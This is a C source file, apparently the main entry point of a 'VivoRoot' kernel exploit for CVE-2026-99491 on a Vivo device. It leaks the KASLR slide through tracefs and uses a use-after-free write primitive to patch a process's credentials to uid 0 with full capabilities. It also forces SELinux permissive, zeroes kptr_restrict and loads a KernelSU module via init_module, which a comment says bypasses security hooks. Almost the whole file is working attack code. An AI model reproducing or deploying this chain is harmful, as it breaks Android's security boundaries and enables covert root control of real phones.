/*
 * VivoRoot CVE-2026-99491 entry point.
 *
 * Chain and store primitives derived from YOUIMARK/cve-2026-99491-vivo-x100s-temproot
 * (MIT), adapted by VivoRoot for runtime boot.img calibration and strict
 * one-attempt-per-boot / no-kill-holder discipline.
 *
 * Modes:
 *   probe   read-only environment readiness report (key=value)
 *   leak    read-only tracefs timer-burst KASLR slide calibration (no UAF)
 *   run     single oracle-gated UAF chain -> gate open -> staged finit_module
 *   loadko  finit_module(path, params) syscall wrapper used by stage.sh
 *   build   print build tag
 */
#include "wacom.h"

struct wprof g_p;

static int g_spray = SPRAY_DEFAULT;
static int g_cpu = 0;
static unsigned long long g_slide;
static const char *g_stage_script = NULL;

static void selinux_set_enforcing_best_effort(void)
{
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);

    if (fd >= 0) {
        (void)write(fd, "1", 1);
        close(fd);
    }
}

static int build_profile_check(void)
{
    struct utsname u;

    if (uname(&u) != 0)
        return -1;
    if (strcmp(u.release, g_p.release) != 0) {
        wlog("[!] kernel %s does not exactly match profile %s\n", u.release, g_p.release);
        return -1;
    }
    if ((long)sysconf(_SC_PAGESIZE) != 4096) {
        wlog("[!] page size is not 4 KiB\n");
        return -1;
    }
    return 0;
}

static int calibrate(void)
{
    unsigned char *raw = malloc(48u << 20);

    if (!raw) return -1;
    g_slide = calibrate_slide(g_cpu, raw, 48u << 20);
    free(raw);
    if (!g_slide || (g_slide & 0x1fffffULL) != 0) {
        wlog("[!] slide %#llx invalid or not 2 MiB aligned\n", g_slide);
        return -1;
    }
    wlog("[+] slide=%#llx\n", g_slide);
    return 0;
}

/* Load a .ko from memory with init_module first (bypasses security_kernel_read_file
 * hooks on the finit_module path), then fall back to finit_module(flags=0). */
int load_ko_preferred(const char *path, const char *params, int allow_finit)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    unsigned char *buf = NULL;
    long sz = 0, off = 0;
    long r = -1;
    int saved = 0;

    if (fd >= 0) {
        off = lseek(fd, 0, SEEK_END);
        lseek(fd, 0, SEEK_SET);
        if (off > 0 && off < (16L << 20)) {
            sz = off;
            buf = malloc((size_t)sz);
            if (buf) {
                off = 0;
                while (off < sz) {
                    ssize_t n = read(fd, buf + off, (size_t)(sz - off));
                    if (n <= 0) break;
                    off += n;
                }
                if (off == sz) {
                    errno = 0;
                    r = syscall(SYS_init_module, buf, (unsigned long)sz,
                                params ? params : "");
                    saved = errno;
                    wlog("[load] init_module(%s, %ld bytes) r=%ld errno=%d (%s)\n",
                         path, sz, r, saved, strerror(saved));
                }
            }
        }
        free(buf);
        close(fd);
    }
    if (r == 0) return 0;
    if (!allow_finit) {
        errno = saved;
        return -saved;
    }
    return finit_module_file(path, params);
}

static int probe_mode(void)
{
    struct utsname u;
    char ctx[128] = "?";
    char enf[16] = "?";
    int fail = 0;

    uname(&u);
    (void)rd_file("/proc/self/attr/current", ctx, sizeof(ctx));
    ctx[strcspn(ctx, "\r\n")] = 0;
    (void)rd_file("/sys/fs/selinux/enforce", enf, sizeof(enf));

    long pagesz = sysconf(_SC_PAGESIZE);
    int uhid_rw = access("/dev/uhid", R_OK | W_OK) == 0;
    int tr_w = access(TRACE "/tracing_on", W_OK) == 0 &&
               access(TRACE "/per_cpu/cpu0/trace_pipe_raw", R_OK) == 0 &&
               access(TRACE "/events/kmem/rss_stat/trigger", W_OK) == 0;
    int kp_w = access(TRACE "/kprobe_events", W_OK) == 0;
    int rel_match = strcmp(u.release, g_p.release) == 0;
    long uptime_sec = -1;
    {
        FILE *f = fopen("/proc/uptime", "r");
        if (f) { if (fscanf(f, "%ld", &uptime_sec) != 1) uptime_sec = -1; fclose(f); }
    }

    printf("release=%s\n", u.release);
    printf("expected_release=%s\n", g_p.release);
    printf("release_match=%d\n", rel_match);
    printf("uid=%d\n", (int)getuid());
    printf("context=%s\n", ctx);
    printf("page_size=%ld\n", pagesz);
    printf("uhid_rw=%d\n", uhid_rw);
    printf("tracefs_rw=%d\n", tr_w);
    printf("kprobe_events_w=%d\n", kp_w);
    printf("selinux_enforce_file=%c\n", enf[0]);
    printf("uptime_sec=%ld\n", uptime_sec);

    if (!rel_match) fail++;
    if (pagesz != 4096) fail++;
    if (!uhid_rw) fail++;
    if (!tr_w) fail++;
    if (enf[0] != '1') fail++;

    /* Also read MemAvailable from meminfo properly. */
    {
        FILE *mf = fopen("/proc/meminfo", "r");
        long avail = -1;
        char l[256];
        if (mf) {
            while (fgets(l, sizeof(l), mf))
                if (strncmp(l, "MemAvailable:", 13) == 0) { avail = atol(l + 13); break; }
            fclose(mf);
        }
        printf("mem_available_kb_exact=%ld\n", avail);
    }
    printf("[result] %s\n", fail ? "NOT READY" : "READY (environment)");
    return fail ? 1 : 0;
}

static int leak_mode(void)
{
    ring_grow(4096);
    if (trace_enable() != 0) {
        trace_disable_events();
        wlog("[!] leak: tracefs kmem events unavailable\n");
        return 1;
    }
    int ok = calibrate();
    trace_disable_events();
    if (ok != 0 || !g_slide) {
        printf("P99491_LEAK_FAIL\n");
        return 1;
    }
    printf("P99491_SLIDE=0x%llx\n", g_slide);
    return 0;
}

/*
 * Child that receives the patched cred.
 * Protocol on inherited fds 3 (go_r) and 4 (st_w):
 *   parent -> 'A': normal handoff to stage script
 *   parent -> 'E': failure after cred patch: restore Enforcing, then park forever
 *   parent -> 'P': failure: park forever without touching anything else
 */
static int child_wait(const char *script_path)
{
    int hello = CHILD_HELLO;
    struct child_report rep;
    char ch = 'A';
    char hb = (char)0x48;

    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        ch = 'P';

    if (ch == 'P' || ch == 'E') {
        if (ch == 'E') {
            selinux_set_enforcing_best_effort();
            char b[16] = "?";
            (void)rd_file("/sys/fs/selinux/enforce", b, sizeof(b));
            wlog("[child] failure path restore enforce=%c (uid=%d euid=%d); parking\n", b[0], getuid(), geteuid());
        }
        close(3);
        close(4);
        stage_park_forever();
        _exit(99);
    }

    do {
        (void)write(4, &hb, sizeof(hb));
    } while (0);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)getuid();
    rep.euid = (int)geteuid();
    wlog("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (write(4, &rep, sizeof(rep)) != (ssize_t)sizeof(rep))
        wlog("[!] child report write failed errno=%d\n", errno);
    close(4);

    if (rep.euid != 0 || rep.uid != 0) {
        wlog("[!] child cred patch did not reach uid=0/euid=0; refusing stage script\n");
        selinux_set_enforcing_best_effort();
        stage_park_forever();
    }
    (void)script_path;
    int rc = stage_run_script(g_stage_script);
    wlog("[child] stage script exit=%d\n", rc);
    fflush(NULL);
    _exit(rc == 0 ? 0 : (rc < 0 ? 60 : (rc > 125 ? 61 : rc)));
}

static int kernelsu_loaded(void)
{
    FILE *fp = fopen("/proc/modules", "r");
    char line[256];
    int found = 0;

    if (!fp) return 0;
    while (fgets(line, sizeof(line), fp)) {
        if (strncmp(line, "kernelsu ", 9) == 0) { found = 1; break; }
    }
    fclose(fp);
    return found;
}

static int mode_run(unsigned long long expect_slide)
{
    pid_t child = -1;
    int go_w = -1, st_r = -1;
    unsigned long long cred = 0, task = 0;
    int cred_touched = 0;
    int ok = 0;
    int st = 0;
    int child_exit = -1;

    if (getuid() != 2000) {
        wlog("[!] run must start as uid 2000 shell (got uid=%d)\n", (int)getuid());
        return 2;
    }
    if (build_profile_check() != 0) {
        return 2;
    }
    {
        char enf[16] = "";
        if (rd_file("/sys/fs/selinux/enforce", enf, sizeof(enf)) != 0 || enf[0] != '1') {
            wlog("[!] SELinux must be Enforcing at run start (got '%c')\n", enf[0]);
            return 2;
        }
    }

    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    if (expect_slide != 0 && g_slide != expect_slide) {
        wlog("[!] slide mismatch run=%#llx preleak=%#llx; aborting before UAF\n",
             g_slide, expect_slide);
        trace_disable_events();
        return 11;
    }

    if (g_stage_script == NULL) {
        wlog("[!] run requires --stage <script>\n");
        trace_disable_events();
        return 12;
    }
    setenv("WACOM99491_STAGE", g_stage_script, 1);

    unsigned char *raw = malloc(48u << 20);
    if (!raw) { trace_disable_events(); return 12; }
    int drc = discover_cred(g_cpu, raw, 48u << 20, &child, &go_w, &st_r, &cred, &task);
    free(raw);
    if (drc != 0 || !cred || !task) {
        wlog("[!] cred/task discovery failed (cred=%#llx task=%#llx); nothing patched\n", cred, task);
        if (child > 0) {
            if (go_w >= 0) { (void)write(go_w, "P", 1); close(go_w); }
            if (st_r >= 0) close(st_r);
            /* Child was never cred-patched, so it is a plain uid-2000 process. */
            kill(child, SIGKILL);
            waitpid(child, NULL, 0);
        }
        trace_disable_events();
        return 12;
    }

    cred_touched = 1;
    if (vr_disarm(task, g_slide, g_spray) != 0)
        wlog("[!] vr_disarm reported issue; continuing with read-back verification later\n");

    if (patch_cred(cred, g_spray) != 0) {
        wlog("[!] cred patch had failed stores\n");
        goto fail_park;
    }
    if (chain_set_bset(cred, g_slide, g_spray) != 0) {
        wlog("[!] chain: full cap_bset failed\n");
        goto fail_park;
    }
    (void)write_store_retry(cred + CRED_CAP_EFFECTIVE, 1, g_spray, "cap.eff.zero");
    wlog("[+] chain: full cap_bset staged\n");

    {
        int wok = 0;
        for (int i = 0; i < 2 && !wok; i++) {
            (void)selinux_window_store(g_slide, g_spray);
            char e[8] = "";
            if (rd_file("/sys/fs/selinux/enforce", e, sizeof(e)) == 0 && e[0] == '0')
                wok = 1;
        }
        if (!wok) {
            wlog("[!] selinux permissive window not confirmed\n");
            goto fail_park;
        }
    }
    wlog("[+] selinux permissive window confirmed (initialized preserved)\n");

    /* The parent is uid 2000: it cannot write kprobe_events, read module
     * addresses or call init_module with CAP_SYS_MODULE. The cred-patched
     * child (full caps after exec, SELinux permissive) opens the vendor gate
     * via `wacom99491 gate` and loads the LKM inside stage.sh. */
    wlog("[+] waking child for root-side gate open and module load\n");

    if (write(go_w, "A", 1) != 1) {
        wlog("[!] wake write failed\n");
        goto fail_park;
    }
    close(go_w);
    go_w = -1;

    {
        struct pollfd pf = { .fd = st_r, .events = POLLIN };
        char hb = 0;
        ssize_t hn = 0;
        struct child_report rep;
        ssize_t got = 0;
        long deadline = now_ms() + 30000;

        while (hn != 1 && now_ms() < deadline) {
            int pr = poll(&pf, 1, 200);
            if (pr < 0) { if (errno == EINTR) continue; break; }
            if (pr == 0) continue;
            hn = read(st_r, &hb, 1);
            if (hn == 0) break;
        }
        memset(&rep, 0, sizeof(rep));
        while (hn == 1 && got < (ssize_t)sizeof(rep) && now_ms() < deadline) {
            int pr = poll(&pf, 1, 500);
            ssize_t rn;
            if (pr < 0) { if (errno == EINTR) continue; break; }
            if (pr == 0) continue;
            rn = read(st_r, (char *)&rep + got, sizeof(rep) - got);
            if (rn <= 0) break;
            got += rn;
        }
        close(st_r);
        st_r = -1;
        if (got == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
            wlog("[+] child report uid=%d euid=%d\n", rep.uid, rep.euid);
        else
            wlog("[!] child report incomplete (got=%zd)\n", got);
    }

    {
        long deadline = now_ms() + 240000;
        pid_t wr = -1;
        while (now_ms() < deadline) {
            wr = waitpid(child, &st, WNOHANG);
            if (wr == child) break;
            if (wr < 0 && errno != EINTR) break;
            usleep(100000);
        }
        if (wr != child) {
            /* Never SIGKILL a child holding patched creds: restore Enforcing
             * best-effort and park ourselves without reaping it. */
            wlog("[!] child did not exit within 90s; restoring enforce best-effort and leaving child untouched\n");
            selinux_set_enforcing_best_effort();
            trace_disable_events();
            gate_cleanup_kprobe();
            printf("P99491_RUN_TIMEOUT\n");
            finish_run();
            stage_park_forever();
            _exit(62);
        }
    }
    child = -1; /* reaped */

    if (WIFEXITED(st)) child_exit = WEXITSTATUS(st);
    else if (WIFSIGNALED(st)) {
        child_exit = -WTERMSIG(st);
        wlog("[!] child terminated by signal %d\n", WTERMSIG(st));
    }
    trace_disable_events();
    gate_cleanup_kprobe();

    {
        char e[8] = "";
        (void)rd_file("/sys/fs/selinux/enforce", e, sizeof(e));
        int klive = kernelsu_loaded();
        ok = (child_exit == 0 && klive && e[0] == '1');
        wlog("[+] run summary: child_exit=%d kernelsu_live=%d enforce_file=%c\n",
             child_exit, klive, e[0]);
        printf("%s\n", ok ? "P99491_RUN_OK" : "P99491_RUN_FAIL");
    }
    finish_run();
    return ok ? 0 : 20;

fail_park:
    if (cred_touched && child > 0) {
        /* Restore Enforcing from the cred-patched child if possible, then park it.
         * Never SIGKILL or waitpid on a process holding patched kernel state. */
        if (go_w >= 0) {
            ssize_t wr = write(go_w, "E", 1);
            (void)wr;
            close(go_w);
            go_w = -1;
        }
        /* Give child a brief moment to write enforce=1 before we read back. */
        usleep(300000);
    }
    if (go_w >= 0) close(go_w);
    if (st_r >= 0) close(st_r);
    gate_cleanup_kprobe();
    trace_disable_events();
    {
        char e[8] = "";
        (void)rd_file("/sys/fs/selinux/enforce", e, sizeof(e));
        wlog("[!] run failed after cred patch; child left parked (do NOT kill); enforce_file=%c\n", e[0]);
        printf("P99491_RUN_PARKED\n");
    }
    finish_run();
    return 30;
}

/* Harmless profile canary: zero the first 8 bytes of sysctl_bootid via one
 * oracle-gated zero-word UAF store and compare /proc/sys/kernel/random/boot_id.
 * Proves the calibrated static .data symbol address is valid on this boot. */
static int canary_mode(void)
{
    char before[64] = "", after[64] = "";
    unsigned long long target;

    if (build_profile_check() != 0)
        return 2;
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] canary: tracefs kmem events unavailable\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    target = g_p.sym_sysctl_bootid + g_slide;
    if (!is_writable(target, g_slide)) {
        wlog("[!] canary: target %#llx outside data window\n", target);
        trace_disable_events();
        return 12;
    }
    if (rd_file("/proc/sys/kernel/random/boot_id", before, sizeof(before)) != 0) {
        wlog("[!] canary: cannot read boot_id\n");
        trace_disable_events();
        return 13;
    }
    before[strcspn(before, "\r\n")] = 0;
    wlog("[canary] slide=%#llx target=%#llx boot_id_before=%s\n", g_slide, target, before);
    if (write_store_retry(target, 1, g_spray, "canary.bootid") != 0) {
        wlog("[!] canary: store not confirmed\n");
        trace_disable_events();
        return 14;
    }
    usleep(30000);
    if (rd_file("/proc/sys/kernel/random/boot_id", after, sizeof(after)) != 0) {
        wlog("[!] canary: cannot re-read boot_id\n");
        trace_disable_events();
        return 15;
    }
    after[strcspn(after, "\r\n")] = 0;
    wlog("[canary] boot_id_after=%s\n", after);
    trace_disable_events();
    if (strcmp(before, after) != 0) {
        wlog("CANARY_CHANGED\n");
        return 0;
    }
    wlog("CANARY_UNCHANGED\n");
    return 1;
}

/* Diagnostic: open the SELinux permissive window with one zero-word store at
 * sym_selinux_state - 7 and report /sys/fs/selinux/enforce afterwards. */
static int window_mode(void)
{
    char enf[16] = "";
    unsigned long long target;

    if (build_profile_check() != 0)
        return 2;
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] window: tracefs kmem events unavailable\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    target = g_p.sym_selinux_state + g_slide - g_p.selinux_window_back;
    if (!is_writable(target, g_slide)) {
        wlog("[!] window: target %#llx outside .data/.bss\n", target);
        trace_disable_events();
        return 12;
    }
    (void)rd_file("/sys/fs/selinux/enforce", enf, sizeof(enf));
    wlog("[window] slide=%#llx target=%#llx enforce_before=%c\n", g_slide, target, enf[0] ? enf[0] : '?');
    if (write_store_retry(target, 1, g_spray, "window.selinux") != 0) {
        wlog("[!] window: store not confirmed\n");
        trace_disable_events();
        return 14;
    }
    usleep(30000);
    memset(enf, 0, sizeof(enf));
    (void)rd_file("/sys/fs/selinux/enforce", enf, sizeof(enf));
    trace_disable_events();
    wlog("[window] enforce_after=%c\n", enf[0] ? enf[0] : '?');
    if (enf[0] == '0') {
        wlog("WINDOW_OPEN\n");
        return 0;
    }
    wlog("WINDOW_CLOSED\n");
    return 1;
}

/* Diagnostic: patch a child cred to uid 0, open the SELinux window, wake the
 * child to run --stage, and wait. Skips the EV_PWR chain entirely. */
static int dump_mode(void)
{
    pid_t child = -1;
    int go_w = -1, st_r = -1;
    unsigned long long cred = 0, task = 0;
    unsigned char *raw;
    char enf[16] = "";
    int st = 0, child_exit = -1;

    if (build_profile_check() != 0)
        return 2;
    if (g_stage_script == NULL) {
        wlog("[!] dump requires --stage <script>\n");
        return 12;
    }
    setenv("WACOM99491_STAGE", g_stage_script, 1);
    ring_grow(4096);
    if (trace_enable() != 0) {
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    wlog("[dump] slide=%#llx\n", g_slide);
    raw = malloc(48u << 20);
    if (!raw) { trace_disable_events(); return 12; }
    int drc = discover_cred(g_cpu, raw, 48u << 20, &child, &go_w, &st_r, &cred, &task);
    free(raw);
    if (drc != 0 || !cred || !task) {
        wlog("[!] dump: cred discovery failed\n");
        if (child > 0) {
            if (go_w >= 0) { (void)write(go_w, "P", 1); close(go_w); }
            if (st_r >= 0) close(st_r);
            kill(child, SIGKILL);
            waitpid(child, NULL, 0);
        }
        trace_disable_events();
        return 12;
    }
    if (vr_disarm(task, g_slide, g_spray) != 0)
        wlog("[!] dump: vr_disarm reported issue; continuing\n");
    if (patch_cred(cred, g_spray) != 0) {
        wlog("[!] dump: patch_cred failed\n");
        if (go_w >= 0) { (void)write(go_w, "P", 1); close(go_w); }
        trace_disable_events();
        return 13;
    }
    wlog("[dump] cred patched; opening selinux window\n");
    (void)selinux_window_store(g_slide, g_spray);
    (void)rd_file("/sys/fs/selinux/enforce", enf, sizeof(enf));
    wlog("[dump] enforce=%c\n", enf[0] ? enf[0] : '?');
    if (write(go_w, "A", 1) != 1) {
        wlog("[!] dump: wake failed\n");
    }
    close(go_w);
    go_w = -1;
    {
        struct pollfd pf = { .fd = st_r, .events = POLLIN };
        char hb = 0;
        ssize_t hn = 0, got = 0;
        struct child_report rep;
        long deadline = now_ms() + 30000;

        while (hn != 1 && now_ms() < deadline) {
            int pr = poll(&pf, 1, 200);
            if (pr < 0) { if (errno == EINTR) continue; break; }
            if (pr == 0) continue;
            hn = read(st_r, &hb, 1);
            if (hn == 0) break;
        }
        memset(&rep, 0, sizeof(rep));
        while (hn == 1 && got < (ssize_t)sizeof(rep) && now_ms() < deadline) {
            int pr = poll(&pf, 1, 500);
            ssize_t rn;
            if (pr < 0) { if (errno == EINTR) continue; break; }
            if (pr == 0) continue;
            rn = read(st_r, (char *)&rep + got, sizeof(rep) - got);
            if (rn <= 0) break;
            got += rn;
        }
        close(st_r);
        st_r = -1;
        wlog("[dump] hb_got=%zd rep_got=%zd magic=%#x uid=%d euid=%d\n",
             hn, got, (unsigned)rep.magic, rep.uid, rep.euid);
    }
    {
        long deadline = now_ms() + 120000;
        pid_t wr = -1;

        while (now_ms() < deadline) {
            wr = waitpid(child, &st, WNOHANG);
            if (wr == child) break;
            if (wr < 0 && errno != EINTR) break;
            usleep(100000);
        }
        if (wr != child) {
            wlog("[!] dump: child did not exit; leaving it untouched\n");
            return 21;
        }
    }
    if (WIFEXITED(st)) child_exit = WEXITSTATUS(st);
    wlog("[dump] child_exit=%d signaled=%d sig=%d\n", child_exit, WIFSIGNALED(st), WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    trace_disable_events();
    return child_exit == 0 ? 0 : 20;
}

/* Diagnostic: zero kptr_restrict at the calibrated address and probe kallsyms. */
static int kptr_mode(void)
{
    unsigned long long target;
    long kp;
    char buf[256];

    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] kptr: tracefs kmem events unavailable\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    target = g_p.sym_kptr_restrict + g_slide;
    kp = rd_num("/proc/sys/kernel/kptr_restrict");
    wlog("[kptr] slide=%#llx target=%#llx before=%ld\n", g_slide, target, kp);
    if (write_store_retry(target, 1, g_spray, "kptr.zero") != 0) {
        wlog("[!] kptr: store not confirmed\n");
        trace_disable_events();
        return 14;
    }
    for (int i = 0; i < 4; i++) {
        kp = rd_num("/proc/sys/kernel/kptr_restrict");
        wlog("[kptr] after[%d]=%ld\n", i, kp);
    }
    {
        FILE *fp = fopen("/proc/kallsyms", "r");
        if (!fp) {
            wlog("[kptr] open kallsyms errno=%d\n", errno);
        } else {
            for (int i = 0; i < 6 && fgets(buf, sizeof(buf), fp); i++)
                wlog("[kallsyms] %s", buf);
            fclose(fp);
        }
    }
    trace_disable_events();
    return 0;
}

/* Root-side vendor gate opening + vrhd helper load. Run from the cred-patched
 * child (uid 0, full caps, SELinux permissive). */
static int gate_mode(const char *work_dir)
{
    int rc;
    char ctx[128] = "?";

    if (build_profile_check() != 0)
        return 2;
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] gate-mode: tracefs kmem events unavailable\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    (void)rd_file("/proc/self/attr/current", ctx, sizeof(ctx));
    ctx[strcspn(ctx, "\r\n")] = 0;
    wlog("[gate-mode] uid=%d euid=%d ctx=%s slide=%#llx work=%s\n",
         (int)getuid(), (int)geteuid(), ctx, g_slide, work_dir ? work_dir : "(null)");
    if (!work_dir || !*work_dir) {
        wlog("[!] gate-mode requires --work <dir>\n");
        trace_disable_events();
        return 12;
    }
    rc = gate_open_all(g_slide, g_spray, work_dir);
    wlog("[gate-mode] gate_open_all rc=%d\n", rc);
    trace_disable_events();
    return rc == 0 ? 0 : 13;
}

/* Diagnostic: dump kprobe_table entries via the vr_rd kprobe read channel. */
static int kpscan_mode(void)
{
    int rc;

    if (build_profile_check() != 0)
        return 2;
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] kpscan: tracefs kmem events unavailable\n");
        trace_disable_events();
        return 10;
    }
    if (calibrate() != 0) {
        trace_disable_events();
        return 11;
    }
    wlog("[kpscan] uid=%d slide=%#llx\n", (int)getuid(), g_slide);
    rc = gate_debug_kprobes(g_slide, g_spray);
    trace_disable_events();
    return rc == 0 ? 0 : 13;
}

int main(int argc, char **argv)
{
    const char *mode = NULL;
    int mode_idx = -1;
    const char *profile_path = "/data/local/tmp/p99491/target.conf";
    const char *work_arg = NULL;
    unsigned long long expect_slide = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);

    /* Mode is the first non-option argument, so both `leak --profile X` and
     * `--profile X leak` work; a leading --profile must never become the mode. */
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--profile") || !strcmp(argv[i], "--stage") ||
            !strcmp(argv[i], "--work") ||
            !strcmp(argv[i], "--expect-slide") || !strcmp(argv[i], "--cpu") ||
            !strcmp(argv[i], "--spray")) {
            if (i + 1 < argc) i++;
            continue;
        }
        mode = argv[i];
        mode_idx = i;
        break;
    }
    if (!mode) mode = "probe";

    if (!strcmp(mode, "loadko")) {
        int ko_idx = -1;
        for (int i = mode_idx + 1; i < argc; i++) {
            if (!strcmp(argv[i], "--profile") || !strcmp(argv[i], "--stage")) {
                if (i + 1 < argc) i++;
                continue;
            }
            ko_idx = i;
            break;
        }
        if (ko_idx < 0) {
            fprintf(stderr, "usage: %s loadko <ko> [params]\n", argv[0]);
            return 2;
        }
        const char *params = (ko_idx + 1 < argc) ? argv[ko_idx + 1] : "allow_shell=1";
        return load_ko_preferred(argv[ko_idx], params, 1) == 0 ? 0 : 1;
    }
    if (!strcmp(mode, "wait")) {
        /* Internal only; cred.c spawn_wait_child execs /proc/self/exe wait. */
        g_completion_path = getenv("WACOM99491_COMPLETION_PATH");
        g_stage_script = getenv("WACOM99491_STAGE");
        return child_wait(g_stage_script);
    }

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--profile") && i + 1 < argc) profile_path = argv[++i];
        else if (!strcmp(argv[i], "--stage") && i + 1 < argc) g_stage_script = argv[++i];
        else if (!strcmp(argv[i], "--work") && i + 1 < argc) work_arg = argv[++i];
        else if (!strcmp(argv[i], "--expect-slide") && i + 1 < argc)
            expect_slide = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray") && i + 1 < argc) g_spray = atoi(argv[++i]);
    }

    if (prof_load(profile_path) != 0) {
        fprintf(stderr, "profile load failed: %s\n", profile_path);
        return 2;
    }

    if (!strcmp(mode, "build")) {
        printf("wacom99491 build=%s release=%s\n", TARGET_BUILD_TAG, g_p.release);
        return 0;
    }
    if (!strcmp(mode, "probe")) return probe_mode();
    if (!strcmp(mode, "leak")) return leak_mode();
    if (!strcmp(mode, "canary")) return canary_mode();
    if (!strcmp(mode, "window")) return window_mode();
    if (!strcmp(mode, "kptr")) return kptr_mode();
    if (!strcmp(mode, "dump")) return dump_mode();
    if (!strcmp(mode, "gate")) return gate_mode(work_arg);
    if (!strcmp(mode, "kpscan")) return kpscan_mode();
    if (!strcmp(mode, "run")) return mode_run(expect_slide);

    fprintf(stderr, "unknown mode %s\n", mode);
    return 2;
}
